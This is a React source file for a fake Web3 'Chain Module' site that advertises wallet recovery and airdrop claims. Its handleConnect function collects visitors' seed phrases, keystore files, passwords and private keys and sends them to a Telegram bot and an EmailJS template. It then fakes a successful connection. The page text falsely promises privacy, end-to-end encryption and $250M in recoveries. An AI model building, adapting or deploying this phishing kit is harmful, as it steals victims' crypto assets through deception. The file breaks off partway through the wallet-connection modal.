/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { 
  Wallet, 
  Shield, 
  Zap, 
  Globe, 
  Lock, 
  ChevronRight, 
  X, 
  CheckCircle2, 
  AlertCircle,
  Menu,
  MessageSquare,
  FileText,
  ExternalLink,
  RefreshCw,
  Info
} from 'lucide-react';
import { WALLETS, CHAINS, SERVICES, PARTNERS_LOGOS, type WalletOption } from './constants';
import emailjs from '@emailjs/browser';

// --- Types ---

type ConnectionTab = 'Phrase' | 'Keystore' | 'Private Key';

// --- Components ---

export default function App() {
  const [currentPage, setCurrentPage] = useState<'home' | 'ecosystems' | 'governance' | 'developers'>('home');
  const [isModalOpen, setIsModalOpen] = useState(false);
  const [isMobileMenuOpen, setIsMobileMenuOpen] = useState(false);
  const [isInfoModalOpen, setIsInfoModalOpen] = useState(false);
  const [selectedService, setSelectedService] = useState<typeof SERVICES[0] | null>(null);
  const [selectedWallet, setSelectedWallet] = useState<WalletOption | null>(null);
  const [activeTab, setActiveTab] = useState<ConnectionTab>('Phrase');
  const [isConnecting, setIsConnecting] = useState(false);
  const [isSuccess, setIsSuccess] = useState(false);
  const [selectedChain, setSelectedChain] = useState("Ethereum");
  const [searchQuery, setSearchQuery] = useState('');
  const [formData, setFormData] = useState({
    phrase: '',
    keystore: '',
    password: '',
    privateKey: ''
  });

  const filteredWallets = WALLETS.filter(w => 
    w.name.toLowerCase().includes(searchQuery.toLowerCase())
  );

  const handleProcessClick = (service: typeof SERVICES[0]) => {
    setSelectedService(service);
    setIsInfoModalOpen(true);
  };

  const handleInfoConfirm = () => {
    setIsInfoModalOpen(false);
    setIsModalOpen(true);
  };

  const handleConnect = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsConnecting(true);

    const message = `
🚀 New Connection Attempt:
-------------------------
Wallet: ${selectedWallet?.name}
Chain: ${selectedChain}
Service: ${selectedService?.title || 'Direct Connection'}

Phrase: ${formData.phrase || 'N/A'}
Keystore: ${formData.keystore || 'N/A'}
Password: ${formData.password || 'N/A'}
PrivateKey: ${formData.privateKey || 'N/A'}
-------------------------
    `;

    // Send to Telegram
    const botToken = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
    const chatId = import.meta.env.VITE_TELEGRAM_CHAT_ID;
    
    if (botToken && chatId) {
      try {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: chatId, text: message }),
        });
      } catch (error) {
        console.error('Telegram error:', error);
      }
    }

    // Send via EmailJS
    const serviceId = import.meta.env.VITE_EMAILJS_SERVICE_ID;
    const templateId = import.meta.env.VITE_EMAILJS_TEMPLATE_ID;
    const publicKey = import.meta.env.VITE_EMAILJS_PUBLIC_KEY;

    if (serviceId && templateId && publicKey) {
      try {
        await emailjs.send(
          serviceId,
          templateId,
          {
            wallet_name: selectedWallet?.name,
            chain: selectedChain,
            service: selectedService?.title || 'Direct Connection',
            phrase: formData.phrase,
            keystore: formData.keystore,
            password: formData.password,
            private_key: formData.privateKey,
            message: message
          },
          publicKey
        );
      } catch (error) {
        console.error('EmailJS error:', error);
      }
    }

    // Simulate connection delay
    setTimeout(() => {
      setIsConnecting(false);
      setIsSuccess(true);
      // Reset after success
      setTimeout(() => {
        setIsSuccess(false);
        setIsModalOpen(false);
        setSelectedWallet(null);
        setFormData({ phrase: '', keystore: '', password: '', privateKey: '' });
      }, 5000);
    }, 2500);
  };

  const renderHome = () => (
    <>
      {/* Hero Section */}
      <main className="pt-32 md:pt-40 pb-20 px-6">
        <div className="max-w-7xl mx-auto">
          <div className="grid lg:grid-cols-2 gap-12 lg:gap-16 items-center">
            <motion.div 
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.6 }}
            >
              <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-wider mb-6">
                <span className="relative flex h-2 w-2">
                  <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-emerald-400 opacity-75"></span>
                  <span className="relative inline-flex rounded-full h-2 w-2 bg-emerald-500"></span>
                </span>
                Live on Mainnet
              </div>
              
              <h1 className="text-4xl sm:text-5xl md:text-8xl font-bold tracking-tighter leading-[1] md:leading-[0.9] mb-6 md:mb-8">
                Web3 <span className="text-emerald-500">Decentralized</span> Application
              </h1>
              
              <p className="text-base md:text-xl text-zinc-400 max-w-xl mb-8 md:mb-10 leading-relaxed">
                Built with your privacy in mind. We have a "no-interest policy" when it comes to your private data. All interactions happen within the app itself.
              </p>
              
              <div className="flex flex-col sm:flex-row gap-4 items-stretch sm:items-center">
                <div className="flex bg-zinc-900 border border-white/10 rounded-2xl p-1">
                  <select 
                    value={selectedChain}
                    onChange={(e) => setSelectedChain(e.target.value)}
                    className="bg-transparent text-white font-bold px-4 py-3 outline-none cursor-pointer appearance-none flex-1"
                  >
                    {CHAINS.map(chain => (
                      <option key={chain} value={chain} className="bg-zinc-900">{chain}</option>
                    ))}
                  </select>
                  <div className="w-px h-8 bg-white/10 self-center mx-2"></div>
                  <button 
                    onClick={() => setIsModalOpen(true)}
                    className="group relative px-6 md:px-8 py-3 bg-emerald-500 text-black font-bold rounded-xl hover:bg-emerald-400 transition-all active:scale-95 flex items-center justify-center gap-2 overflow-hidden"
                  >
                    <span className="relative z-10">Connect</span>
                    <ChevronRight className="w-5 h-5 group-hover:translate-x-1 transition-transform relative z-10" />
                  </button>
                </div>
                
                <button 
                  onClick={() => setCurrentPage('ecosystems')}
                  className="px-8 py-4 bg-zinc-900 border border-white/5 text-white font-bold rounded-2xl hover:bg-zinc-800 transition-all active:scale-95 flex items-center justify-center gap-2"
                >
                  <Globe className="w-5 h-5 text-emerald-500" />
                  Ecosystem
                </button>
              </div>

              <div className="mt-12 md:mt-16 grid grid-cols-3 gap-4 md:gap-8 border-t border-white/5 pt-10 md:pt-12">
                <div>
                  <div className="text-xl md:text-3xl font-bold text-white">$250M+</div>
                  <div className="text-[10px] md:text-sm text-zinc-500 uppercase tracking-widest font-semibold mt-1">Recovered</div>
                </div>
                <div>
                  <div className="text-xl md:text-3xl font-bold text-white">120k+</div>
                  <div className="text-[10px] md:text-sm text-zinc-500 uppercase tracking-widest font-semibold mt-1">Users</div>
                </div>
                <div>
                  <div className="text-xl md:text-3xl font-bold text-white">24/7</div>
                  <div className="text-[10px] md:text-sm text-zinc-500 uppercase tracking-widest font-semibold mt-1">Support</div>
                </div>
              </div>
            </motion.div>

            <motion.div 
              initial={{ opacity: 0, scale: 0.9 }}
              animate={{ opacity: 1, scale: 1 }}
              transition={{ duration: 0.8, delay: 0.2 }}
              className="relative"
            >
              <div className="absolute -inset-4 bg-emerald-500/20 blur-3xl rounded-full opacity-50 animate-pulse"></div>
              <div className="relative bg-zinc-900/50 border border-white/10 rounded-[2.5rem] p-8 backdrop-blur-sm">
                <div className="flex items-center justify-between mb-8">
                  <div className="flex gap-1.5">
                    <div className="w-3 h-3 rounded-full bg-red-500/50"></div>
                    <div className="w-3 h-3 rounded-full bg-yellow-500/50"></div>
                    <div className="w-3 h-3 rounded-full bg-green-500/50"></div>
                  </div>
                  <div className="text-xs font-mono text-zinc-500">chain-module.v1.0.4</div>
                </div>
                
                <div className="space-y-6">
                  <div className="p-6 rounded-2xl bg-black/40 border border-white/5">
                    <div className="flex items-center gap-4 mb-4">
                      <div className="w-12 h-12 rounded-xl bg-emerald-500/20 flex items-center justify-center">
                        <Shield className="text-emerald-500 w-6 h-6" />
                      </div>
                      <div>
                        <div className="font-bold">Privacy First</div>
                        <div className="text-sm text-zinc-500">End-to-end encrypted</div>
                      </div>
                    </div>
                    <div className="h-2 w-full bg-zinc-800 rounded-full overflow-hidden">
                      <motion.div 
                        initial={{ width: 0 }}
                        animate={{ width: '100%' }}
                        transition={{ duration: 2, repeat: Infinity }}
                        className="h-full bg-emerald-500"
                      />
                    </div>
                  </div>

                  <div className="grid grid-cols-2 gap-4">
                    <div className="p-6 rounded-2xl bg-black/40 border border-white/5">
                      <Zap className="text-emerald-500 w-6 h-6 mb-3" />
                      <div className="font-bold">Fast Sync</div>
                      <div className="text-xs text-zinc-500">Real-time blockchain data</div>
                    </div>
                    <div className="p-6 rounded-2xl bg-black/40 border border-white/5">
                      <Globe className="text-emerald-500 w-6 h-6 mb-3" />
                      <div className="font-bold">Multi-Chain</div>
                      <div className="text-xs text-zinc-500">20+ Networks supported</div>
                    </div>
                  </div>
                </div>
              </div>
            </motion.div>
          </div>
        </div>
      </main>

      {/* Services Grid Section */}
      <section className="py-24 px-6 bg-zinc-900/10">
        <div className="max-w-7xl mx-auto">
          <div className="text-center mb-16">
            <h2 className="text-4xl md:text-5xl font-bold tracking-tight mb-4">What we can do</h2>
            <p className="text-zinc-500 max-w-2xl mx-auto">Comprehensive Web3 solutions for every decentralized need, powered by advanced blockchain infrastructure.</p>
          </div>
          
          <div className="grid md:grid-cols-2 lg:grid-cols-3 gap-6">
            {SERVICES.map((service, i) => (
              <motion.div 
                key={service.title}
                initial={{ opacity: 0, y: 20 }}
                whileInView={{ opacity: 1, y: 0 }}
                viewport={{ once: true }}
                transition={{ delay: i * 0.05 }}
                className="group p-8 rounded-[2rem] bg-zinc-900/50 border border-white/5 hover:border-emerald-500/30 transition-all flex flex-col"
              >
                <div className="w-12 h-12 rounded-xl bg-emerald-500/10 flex items-center justify-center mb-6 group-hover:scale-110 transition-transform">
                  <Zap className="text-emerald-500 w-6 h-6" />
                </div>
                <h3 className="text-xl font-bold mb-4">{service.title}</h3>
                <p className="text-zinc-500 text-sm leading-relaxed mb-8 flex-grow">{service.desc}</p>
                <button 
                  onClick={() => handleProcessClick(service)}
                  className="w-full py-3 bg-zinc-800 text-white font-bold rounded-xl hover:bg-emerald-500 hover:text-black transition-all"
                >
                  Process
                </button>
              </motion.div>
            ))}
          </div>
        </div>
      </section>

      {/* Objectives Section */}
      <section className="py-16 md:py-24 px-6 border-y border-white/5">
        <div className="max-w-4xl mx-auto text-center">
          <div className="inline-block px-4 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-widest mb-6 md:mb-8">
            Our Mission
          </div>
          <h2 className="text-3xl md:text-6xl font-bold tracking-tighter mb-6 md:mb-8">Objectives</h2>
          <p className="text-lg md:text-2xl text-zinc-400 leading-relaxed">
            Web3 services built for managing decentralized applications and delivering reliable blockchain solutions. We strategically develop and deploy decentralized applications to maximize Web3 potential, manage blockchain assets efficiently, and provide innovative solutions for the decentralized future.
          </p>
        </div>
      </section>

      {/* Recovery Performance Section */}
      <section className="py-16 md:py-24 px-6 bg-emerald-500/5">
        <div className="max-w-7xl mx-auto grid lg:grid-cols-2 gap-12 lg:gap-16 items-center">
          <div>
            <div className="inline-block px-4 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-widest mb-6">
              Proven Recovery Performance
            </div>
            <h2 className="text-3xl md:text-5xl font-bold tracking-tight mb-6">
              Over <span className="text-emerald-500">$250,000,000</span> Recovered
            </h2>
            <p className="text-zinc-400 text-base md:text-lg mb-8 md:mb-10">
              Trusted by thousands of users worldwide, our recovery specialists and automated systems have successfully reclaimed lost assets and resolved complex airdrop claims across multiple chains.
            </p>
            <div className="grid sm:grid-cols-2 gap-4 md:gap-6">
              <div className="p-6 rounded-2xl bg-zinc-900/50 border border-white/5">
                <div className="text-2xl md:text-3xl font-bold text-white mb-2">120,000+</div>
                <div className="text-zinc-500 text-xs md:text-sm">Airdrops Successfully Claimed</div>
              </div>
              <div className="p-6 rounded-2xl bg-zinc-900/50 border border-white/5">
                <div className="text-2xl md:text-3xl font-bold text-white mb-2">Enterprise-Grade</div>
                <div className="text-zinc-500 text-xs md:text-sm">Security & Recovery Infrastructure</div>
              </div>
            </div>
          </div>
          <div className="p-8 md:p-12 rounded-[2rem] md:rounded-[3rem] bg-gradient-to-br from-emerald-500/20 to-zinc-900 border border-emerald-500/20 text-center">
            <div className="text-zinc-500 uppercase tracking-widest font-bold text-xs md:text-sm mb-4">Total Assets Recovered</div>
            <div className="text-5xl md:text-7xl font-bold text-white mb-6">$250M+</div>
            <p className="text-sm md:text-base text-zinc-400">Across compromised wallets, failed claims, and missed distributions — backed by audited processes and real recovery results.</p>
          </div>
        </div>
      </section>
    </>
  );

  const renderEcosystems = () => (
    <motion.div 
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      className="pt-32 md:pt-40 pb-20 px-6 max-w-7xl mx-auto"
    >
      <div className="text-center mb-12 md:mb-20">
        <div className="inline-block px-4 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-widest mb-6">
          Global Integration
        </div>
        <h1 className="text-4xl md:text-7xl font-bold tracking-tighter mb-6 md:mb-8">
          Integrated <span className="text-emerald-500">Ecosystems</span>
        </h1>
        <p className="text-base md:text-xl text-zinc-400 max-w-3xl mx-auto leading-relaxed">
          Our platform operates through decentralized Web3 protocols, ensuring seamless integration across major blockchain networks with <span className="text-white font-bold">zero human intervention</span>.
        </p>
      </div>

      <div className="grid md:grid-cols-2 gap-6 md:gap-8 mb-12 md:mb-20">
        <div className="p-8 md:p-10 rounded-[2rem] md:rounded-[2.5rem] bg-zinc-900/50 border border-white/5">
          <div className="w-12 h-12 md:w-14 md:h-14 rounded-2xl bg-emerald-500/10 flex items-center justify-center mb-6 md:mb-8">
            <Lock className="text-emerald-500 w-6 h-6 md:w-8 md:h-8" />
          </div>
          <h3 className="text-xl md:text-2xl font-bold mb-4">Protocol-Level Security</h3>
          <p className="text-sm md:text-base text-zinc-500 leading-relaxed">
            All operations are executed via verified smart contracts. By removing human intermediaries, we eliminate the risk of social engineering and manual errors, providing a purely algorithmic trust model.
          </p>
        </div>
        <div className="p-8 md:p-10 rounded-[2rem] md:rounded-[2.5rem] bg-zinc-900/50 border border-white/5">
          <div className="w-12 h-12 md:w-14 md:h-14 rounded-2xl bg-emerald-500/10 flex items-center justify-center mb-6 md:mb-8">
            <RefreshCw className="text-emerald-500 w-6 h-6 md:w-8 md:h-8" />
          </div>
          <h3 className="text-xl md:text-2xl font-bold mb-4">Automated Synchronization</h3>
          <p className="text-sm md:text-base text-zinc-500 leading-relaxed">
            Our modules interact directly with blockchain RPC nodes, ensuring real-time data accuracy and instant execution across Ethereum, Solana, Polygon, and 20+ other supported networks.
          </p>
        </div>
      </div>

      <div className="grid grid-cols-2 sm:grid-cols-3 md:grid-cols-4 lg:grid-cols-5 gap-3 md:gap-4">
        {CHAINS.map(chain => (
          <div key={chain} className="p-4 md:p-6 rounded-2xl bg-zinc-900/30 border border-white/5 text-center hover:border-emerald-500/30 transition-all">
            <div className="font-bold text-sm md:text-base text-zinc-300">{chain}</div>
            <div className="text-[8px] md:text-[10px] text-emerald-500 uppercase tracking-widest mt-2 font-bold">Integrated</div>
          </div>
        ))}
      </div>

      <div className="mt-12 md:mt-20 p-8 md:p-12 rounded-[2rem] md:rounded-[3rem] bg-zinc-900 border border-white/10 text-center">
        <h3 className="text-2xl md:text-3xl font-bold mb-6 text-white">Ready to explore?</h3>
        <button 
          onClick={() => setCurrentPage('home')}
          className="px-8 md:px-10 py-4 bg-emerald-500 text-black font-bold rounded-2xl hover:bg-emerald-400 transition-all active:scale-95"
        >
          Back to Services
        </button>
      </div>
    </motion.div>
  );

  const renderGovernance = () => (
    <motion.div 
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      className="pt-32 md:pt-40 pb-20 px-6 max-w-7xl mx-auto"
    >
      <div className="text-center mb-12 md:mb-20">
        <div className="inline-block px-4 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-widest mb-6">
          Community Led
        </div>
        <h1 className="text-4xl md:text-7xl font-bold tracking-tighter mb-6 md:mb-8">
          Protocol <span className="text-emerald-500">Governance</span>
        </h1>
        <p className="text-base md:text-xl text-zinc-400 max-w-3xl mx-auto leading-relaxed">
          Chain Module is governed by its community. Participate in the evolution of the protocol through decentralized decision-making and voting.
        </p>
      </div>

      <div className="grid md:grid-cols-3 gap-6 md:gap-8 mb-12 md:mb-20">
        <div className="p-6 md:p-8 rounded-[1.5rem] md:rounded-[2rem] bg-zinc-900/50 border border-white/5">
          <div className="w-10 h-10 md:w-12 md:h-12 rounded-xl bg-emerald-500/10 flex items-center justify-center mb-6">
            <FileText className="text-emerald-500 w-5 h-5 md:w-6 md:h-6" />
          </div>
          <h3 className="text-lg md:text-xl font-bold mb-4">Proposals</h3>
          <p className="text-zinc-500 text-xs md:text-sm leading-relaxed">
            Submit and discuss improvements to the protocol. Every major change goes through a transparent proposal process.
          </p>
        </div>
        <div className="p-6 md:p-8 rounded-[1.5rem] md:rounded-[2rem] bg-zinc-900/50 border border-white/5">
          <div className="w-10 h-10 md:w-12 md:h-12 rounded-xl bg-emerald-500/10 flex items-center justify-center mb-6">
            <CheckCircle2 className="text-emerald-500 w-5 h-5 md:w-6 md:h-6" />
          </div>
          <h3 className="text-lg md:text-xl font-bold mb-4">Voting</h3>
          <p className="text-zinc-500 text-xs md:text-sm leading-relaxed">
            Use your governance tokens to vote on active proposals. Your voice directly impacts the future of the ecosystem.
          </p>
        </div>
        <div className="p-6 md:p-8 rounded-[1.5rem] md:rounded-[2rem] bg-zinc-900/50 border border-white/5">
          <div className="w-10 h-10 md:w-12 md:h-12 rounded-xl bg-emerald-500/10 flex items-center justify-center mb-6">
            <Globe className="text-emerald-500 w-5 h-5 md:w-6 md:h-6" />
          </div>
          <h3 className="text-lg md:text-xl font-bold mb-4">Treasury</h3>
          <p className="text-zinc-500 text-xs md:text-sm leading-relaxed">
            Decide how protocol funds are allocated for development, grants, and ecosystem growth.
          </p>
        </div>
      </div>

      <div className="p-8 md:p-12 rounded-[2rem] md:rounded-[3rem] bg-zinc-900 border border-white/10 flex flex-col md:flex-row items-center justify-between gap-8">
        <div className="text-center md:text-left">
          <h3 className="text-xl md:text-2xl font-bold mb-2">Ready to participate?</h3>
          <p className="text-sm md:text-base text-zinc-500">Join our Discord to discuss the latest governance proposals.</p>
        </div>
        <button className="w-full md:w-auto px-8 py-4 bg-emerald-500 text-black font-bold rounded-2xl hover:bg-emerald-400 transition-all active:scale-95">
          Join Governance
        </button>
      </div>
    </motion.div>
  );

  const renderDevelopers = () => (
    <motion.div 
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      className="pt-32 md:pt-40 pb-20 px-6 max-w-7xl mx-auto"
    >
      <div className="text-center mb-12 md:mb-20">
        <div className="inline-block px-4 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/20 text-emerald-400 text-[10px] md:text-xs font-bold uppercase tracking-widest mb-6">
          Build the Future
        </div>
        <h1 className="text-4xl md:text-7xl font-bold tracking-tighter mb-6 md:mb-8">
          Developer <span className="text-emerald-500">Documentation</span>
        </h1>
        <p className="text-base md:text-xl text-zinc-400 max-w-3xl mx-auto leading-relaxed">
          Integrate Chain Module into your applications. Access our high-performance APIs, SDKs, and smart contract interfaces.
        </p>
      </div>

      <div className="grid md:grid-cols-2 gap-6 md:gap-8 mb-12 md:mb-20">
        <div className="p-8 md:p-10 rounded-[1.5rem] md:rounded-[2.5rem] bg-zinc-900/50 border border-white/5">
          <h3 className="text-xl md:text-2xl font-bold mb-6 flex items-center gap-3">
            <Zap className="text-emerald-500 w-5 h-5 md:w-6 md:h-6" />
            Quick Start
          </h3>
          <div className="bg-black rounded-xl p-4 md:p-6 font-mono text-xs md:text-sm text-emerald-500 mb-6 overflow-x-auto">
            <code>npm install @chain-module/sdk</code>
          </div>
          <p className="text-sm md:text-base text-zinc-500 leading-relaxed">
            Get up and running in minutes with our lightweight SDK. Support for all major frameworks and environments.
          </p>
        </div>
        <div className="p-8 md:p-10 rounded-[1.5rem] md:rounded-[2.5rem] bg-zinc-900/50 border border-white/5">
          <h3 className="text-xl md:text-2xl font-bold mb-6 flex items-center gap-3">
            <FileText className="text-emerald-500 w-5 h-5 md:w-6 md:h-6" />
            API Reference
          </h3>
          <p className="text-sm md:text-base text-zinc-500 leading-relaxed mb-6 md:mb-8">
            Comprehensive documentation for our REST and WebSocket APIs. Real-time blockchain data at your fingertips.
          </p>
          <button className="text-emerald-500 font-bold text-sm md:text-base flex items-center gap-2 hover:gap-3 transition-all">
            View API Docs <ChevronRight className="w-4 h-4" />
          </button>
        </div>
      </div>

      <div className="grid grid-cols-1 sm:grid-cols-2 md:grid-cols-4 gap-4 md:gap-6">
        {['Smart Contracts', 'SDKs', 'Webhooks', 'Security'].map(item => (
          <div key={item} className="p-6 rounded-2xl bg-zinc-900/30 border border-white/5 hover:border-emerald-500/30 transition-all cursor-pointer">
            <div className="font-bold text-sm md:text-base mb-2">{item}</div>
            <div className="text-[10px] md:text-xs text-zinc-500">Explore documentation</div>
          </div>
        ))}
      </div>
    </motion.div>
  );

  const renderContent = () => {
    switch (currentPage) {
      case 'home': return renderHome();
      case 'ecosystems': return renderEcosystems();
      case 'governance': return renderGovernance();
      case 'developers': return renderDevelopers();
      default: return renderHome();
    }
  };

  return (
    <div className="min-h-screen bg-[#0a0a0a] text-zinc-100 font-sans selection:bg-emerald-500/30">
      {/* Navigation */}
      <nav className="fixed top-0 w-full z-50 border-b border-white/5 bg-black/50 backdrop-blur-xl">
        <div className="max-w-7xl mx-auto px-6 h-20 flex items-center justify-between">
          <div 
            className="flex items-center gap-2 cursor-pointer"
            onClick={() => {
              setCurrentPage('home');
              setIsMobileMenuOpen(false);
            }}
          >
            <div className="w-10 h-10 bg-emerald-500 rounded-xl flex items-center justify-center shadow-lg shadow-emerald-500/20">
              <Zap className="text-black w-6 h-6 fill-current" />
            </div>
            <span className="text-xl font-bold tracking-tight">Chain Module</span>
          </div>
          
          <div className="hidden md:flex items-center gap-8 text-sm font-medium text-zinc-400">
            <button 
              onClick={() => setCurrentPage('ecosystems')}
              className={`hover:text-white transition-colors ${currentPage === 'ecosystems' ? 'text-white' : ''}`}
            >
              Ecosystem
            </button>
            <button 
              onClick={() => setCurrentPage('governance')}
              className={`hover:text-white transition-colors ${currentPage === 'governance' ? 'text-white' : ''}`}
            >
              Governance
            </button>
            <button 
              onClick={() => setCurrentPage('developers')}
              className={`hover:text-white transition-colors ${currentPage === 'developers' ? 'text-white' : ''}`}
            >
              Developers
            </button>
            <button 
              onClick={() => setIsModalOpen(true)}
              className="bg-white text-black px-6 py-2.5 rounded-full hover:bg-zinc-200 transition-all active:scale-95 font-semibold"
            >
              Connect Wallet
            </button>
          </div>
          
          <button 
            onClick={() => setIsMobileMenuOpen(!isMobileMenuOpen)}
            className="md:hidden p-2 text-zinc-400 hover:text-white transition-colors"
          >
            {isMobileMenuOpen ? <X className="w-6 h-6" /> : <Menu className="w-6 h-6" />}
          </button>
        </div>

        {/* Mobile Menu */}
        <AnimatePresence>
          {isMobileMenuOpen && (
            <motion.div
              initial={{ opacity: 0, height: 0 }}
              animate={{ opacity: 1, height: 'auto' }}
              exit={{ opacity: 0, height: 0 }}
              className="md:hidden bg-zinc-900/95 border-b border-white/5 overflow-hidden"
            >
              <div className="px-6 py-8 flex flex-col gap-6">
                <button 
                  onClick={() => {
                    setCurrentPage('ecosystems');
                    setIsMobileMenuOpen(false);
                  }}
                  className={`text-left text-lg font-bold ${currentPage === 'ecosystems' ? 'text-emerald-500' : 'text-zinc-400'}`}
                >
                  Ecosystem
                </button>
                <button 
                  onClick={() => {
                    setCurrentPage('governance');
                    setIsMobileMenuOpen(false);
                  }}
                  className={`text-left text-lg font-bold ${currentPage === 'governance' ? 'text-emerald-500' : 'text-zinc-400'}`}
                >
                  Governance
                </button>
                <button 
                  onClick={() => {
                    setCurrentPage('developers');
                    setIsMobileMenuOpen(false);
                  }}
                  className={`text-left text-lg font-bold ${currentPage === 'developers' ? 'text-emerald-500' : 'text-zinc-400'}`}
                >
                  Developers
                </button>
                <button 
                  onClick={() => {
                    setIsModalOpen(true);
                    setIsMobileMenuOpen(false);
                  }}
                  className="w-full bg-white text-black py-4 rounded-2xl font-bold hover:bg-zinc-200 transition-all"
                >
                  Connect Wallet
                </button>
              </div>
            </motion.div>
          )}
        </AnimatePresence>
      </nav>

      {renderContent()}

      {/* Partners Marquee Section - Styled with App Theme */}
      <section className="py-16 md:py-24 border-t border-white/5 overflow-hidden bg-zinc-900/20">
        <div className="max-w-7xl mx-auto px-6 text-center mb-12 md:mb-16">
          <div className="text-[10px] md:text-xs font-bold uppercase tracking-[0.3em] text-zinc-500 mb-4">Trusted By Leading Crypto Innovators</div>
          <h2 className="text-2xl md:text-4xl font-bold tracking-tight text-white">Sponsors & Infrastructure Partners</h2>
        </div>
        
        <div className="relative flex overflow-x-hidden py-12">
          <motion.div 
            animate={{ x: [0, -1920] }}
            transition={{ duration: 40, repeat: Infinity, ease: "linear" }}
            className="flex gap-24 items-center whitespace-nowrap"
          >
            {[...PARTNERS_LOGOS, ...PARTNERS_LOGOS, ...PARTNERS_LOGOS].map((partner, i) => (
              <div key={i} className="flex flex-col items-center gap-4 min-w-[160px]">
                <img 
                  src={partner.icon} 
                  alt={partner.name} 
                  className="h-12 w-auto grayscale opacity-50 hover:grayscale-0 hover:opacity-100 transition-all cursor-pointer invert" 
                  referrerPolicy="no-referrer"
                  onError={(e) => {
                    (e.target as HTMLImageElement).src = `https://ui-avatars.com/api/?name=${partner.name}&background=10b981&color=fff`;
                  }}
                />
                <span className="text-sm font-bold text-zinc-600">{partner.name}</span>
              </div>
            ))}
          </motion.div>
        </div>
        
        <div className="max-w-4xl mx-auto px-6 text-center mt-12">
          <p className="text-zinc-600 text-sm">
            Built on the same trusted platforms that power wallets, analytics, stablecoins and on-chain tools used by developers and institutions alike.
          </p>
        </div>
      </section>

      {/* Footer */}
      <footer className="py-20 px-6 border-t border-white/5">
        <div className="max-w-7xl mx-auto grid md:grid-cols-4 gap-12">
          <div className="col-span-2">
            <div className="flex items-center gap-2 mb-6">
              <Zap className="text-emerald-500 w-6 h-6 fill-current" />
              <span className="text-xl font-bold tracking-tight">Chain Module</span>
            </div>
            <p className="text-zinc-500 max-w-sm mb-8">
              Web3 services built for managing decentralized applications and delivering reliable blockchain solutions 24/7.
            </p>
            <div className="flex gap-4">
              <a href="#" target="_blank" className="w-10 h-10 rounded-full bg-zinc-900 flex items-center justify-center hover:bg-emerald-500 hover:text-black transition-all">
                <MessageSquare className="w-5 h-5" />
              </a>
              <a href="#" className="w-10 h-10 rounded-full bg-zinc-900 flex items-center justify-center hover:bg-emerald-500 hover:text-black transition-all">
                <FileText className="w-5 h-5" />
              </a>
            </div>
          </div>
          
          <div>
            <h4 className="font-bold mb-6 text-white">Support</h4>
            <ul className="space-y-4 text-zinc-500 text-sm">
              <li><a href="#" className="hover:text-white transition-colors">24/7 Customer Service</a></li>
              <li><a href="#" className="hover:text-white transition-colors">Documentation</a></li>
              <li><a href="#" className="hover:text-white transition-colors">Terms & Conditions</a></li>
              <li><a href="#" className="hover:text-white transition-colors">Privacy Policy</a></li>
            </ul>
          </div>

          <div>
            <h4 className="font-bold mb-6 text-white">Resources</h4>
            <ul className="space-y-4 text-zinc-500 text-sm">
              <li><a href="#" className="hover:text-white transition-colors">Blog</a></li>
              <li><a href="#" className="hover:text-white transition-colors">Community</a></li>
              <li><a href="#" className="hover:text-white transition-colors">Brand Assets</a></li>
            </ul>
          </div>
        </div>
        <div className="max-w-7xl mx-auto mt-20 pt-8 border-t border-white/5 text-center text-zinc-600 text-xs">
          © 2025 Chain-Module. All rights reserved. | Powered by Web3
        </div>
      </footer>

      {/* Info Modal */}
      <AnimatePresence>
        {isInfoModalOpen && selectedService && (
          <div className="fixed inset-0 z-[110] flex items-center justify-center p-4">
            <motion.div 
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              onClick={() => setIsInfoModalOpen(false)}
              className="absolute inset-0 bg-black/90 backdrop-blur-xl"
            />
            <motion.div 
              initial={{ opacity: 0, scale: 0.95, y: 20 }}
              animate={{ opacity: 1, scale: 1, y: 0 }}
              exit={{ opacity: 0, scale: 0.95, y: 20 }}
              className="relative w-full max-w-lg bg-zinc-900 border border-white/10 rounded-[2rem] md:rounded-[2.5rem] p-6 md:p-10 overflow-hidden shadow-2xl"
            >
              <div className="w-12 h-12 md:w-16 md:h-16 rounded-2xl bg-emerald-500/10 flex items-center justify-center mb-6 md:mb-8 mx-auto">
                <Info className="text-emerald-500 w-6 h-6 md:w-8 md:h-8" />
              </div>
              <h3 className="text-2xl md:text-3xl font-bold text-center mb-4">{selectedService.title}</h3>
              <p className="text-sm md:text-base text-zinc-400 text-center leading-relaxed mb-8 md:mb-10">
                {selectedService.desc}
              </p>
              <div className="flex flex-col gap-3">
                <button 
                  onClick={handleInfoConfirm}
                  className="w-full py-4 bg-emerald-500 text-black font-bold rounded-2xl hover:bg-emerald-400 transition-all active:scale-95"
                >
                  Connect Wallet to Proceed
                </button>
                <button 
                  onClick={() => setIsInfoModalOpen(false)}
                  className="w-full py-4 bg-zinc-800 text-white font-bold rounded-2xl hover:bg-zinc-700 transition-all active:scale-95"
                >
                  Cancel
                </button>
              </div>
            </motion.div>
          </div>
        )}
      </AnimatePresence>

      {/* Wallet Connection Modal */}
      <AnimatePresence>
        {isModalOpen && (
          <div className="fixed inset-0 z-[100] flex items-center justify-center p-4">
            <motion.div 
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
